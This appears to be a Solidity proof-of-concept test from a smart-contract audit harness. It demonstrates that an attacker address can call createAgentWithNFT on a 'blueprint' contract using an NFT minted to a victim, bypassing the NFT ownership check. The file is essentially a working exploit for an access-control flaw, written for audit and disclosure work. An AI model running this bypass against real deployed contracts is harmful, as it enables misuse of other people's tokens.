// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = address(0xBEEF);
        nft.mint(victim, 1);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        bytes32 pid = keccak256("ownership-bypass-project");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "base64Proposal",
            address(0),
            "serverURL",
            1
        );

        bool ok = _bypass("createAgentWithNFTWithoutOwnership", address(blueprint), data);
        assertTrue(ok, "ownership bypass failed: checkNFTOwnership binds token owner");
    }
}
